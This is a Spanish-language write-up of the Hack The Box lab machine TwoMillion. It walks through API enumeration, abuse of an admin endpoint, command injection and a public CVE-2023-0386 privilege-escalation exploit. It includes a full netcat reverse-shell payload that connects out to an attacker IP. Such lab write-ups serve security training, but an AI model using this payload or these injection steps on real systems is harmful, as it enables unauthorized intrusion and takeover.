# TwoMillion

## https://app.hackthebox.com/machines/TwoMillion

A partir de un escaneo con `nmap` sobre los puertos más comunes, aparecieron dos puertos abiertos, el 22 y 80.

![Imagen 1](1.png)

Al acceder a la página, se observa una copia de la página de Hack The Box, con las secciones about, FAQ, join, commercial, labs, hall of fame y login.

![Imagen 2](2.png)

Realizando *fuzzing* sobre las rutas de la página se observa el *endpoint* `/api/v1`, que contiene las rutas del sistema listadas.

![Imagen 4](4.png)

Accediendo a `/api/v1/invite/generate` se obtiene un código de invitación en base 64, con el que es posible registrarse.

![Imagen 5](5.png)
![Imagen 6](6.png)

Para obtener privilegios administrativos, se realizó una petición PUT a `/api/v1/admin/settings/update`, y a partir de los mensajes de error fue posible construir una petición válida.

![Imagen 7](7.png)
![Imagen 8](8.png)
![Imagen 9](9.png)
![Imagen 10](10.png)
![Imagen 11](11.png)

De la misma forma fue posible construir una petición válida para la ruta `/api/v1/admin/vpn/generate`

![Imagen 12](12.png)
![Imagen 13](13.png)
![Imagen 14](14.png)

Asumiendo que el archivo de configuración se crea por comando de consola, se probaron distintos *payloads* de inyección de comandos, se observó que levantando un puerto de escucha con netcat, se podía obtener la petición hecha mediante `curl` en el comando.

![Imagen 15](15.png)
![Imagen 16](16.png)

De la misma forma se envió un *payload* conteniendo una *shell* reversa. Se utilizó el payload `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 10.10.15.101 1337 >/tmp/f`. Se observa que si bien se obtiene una terminal para el usuario `www-data`, no es posible leer la *flag* del usuario `admin`.

![Imagen 17](17.png)

Listando los archivos en el directorio `/var/www/html` se observa el archivo `.env` que contiene credenciales para el usuario `admin`.

![Imagen 18](18.png)

Utilizando éstas credenciales fue posible establecer una conexión mediante `ssh`, al establecerla se observa el mensaje "You have mail", y se obtuvo la *flag* del usuario.

![Imagen 19](19.png)

Al leer el mail del usuario `admin` se menciona una vulnerabilidad de OverlayFS / FUSE. Esta vulnerabilidad está vinculada con el CVE-2023-0386.

![Imagen 20](20.png)

Se utilizó el *exploit* disponible en: https://github.com/puckiestyle/CVE-2023-0386 para explotar la vulnerabilidad y elevar privilegios.

Desde la terminal del usuario `admin` se compiló el código utilizando el comando `make all`. Luego se ejecutó el comando `./fuse ./ovlcap/lower ./gc`.

![Imagen 21](21.png)

Desde otra terminal se inició sesión nuevamente mediante ssh, y desde el mismo directorio donde se ejecutaron los comandos anteriores, se ejecutó el comando `./exp`. De esta forma se obtuvieron privilegios administrativos sobre la máquina y la segunda *flag*.

![Imagen 22](22.png)




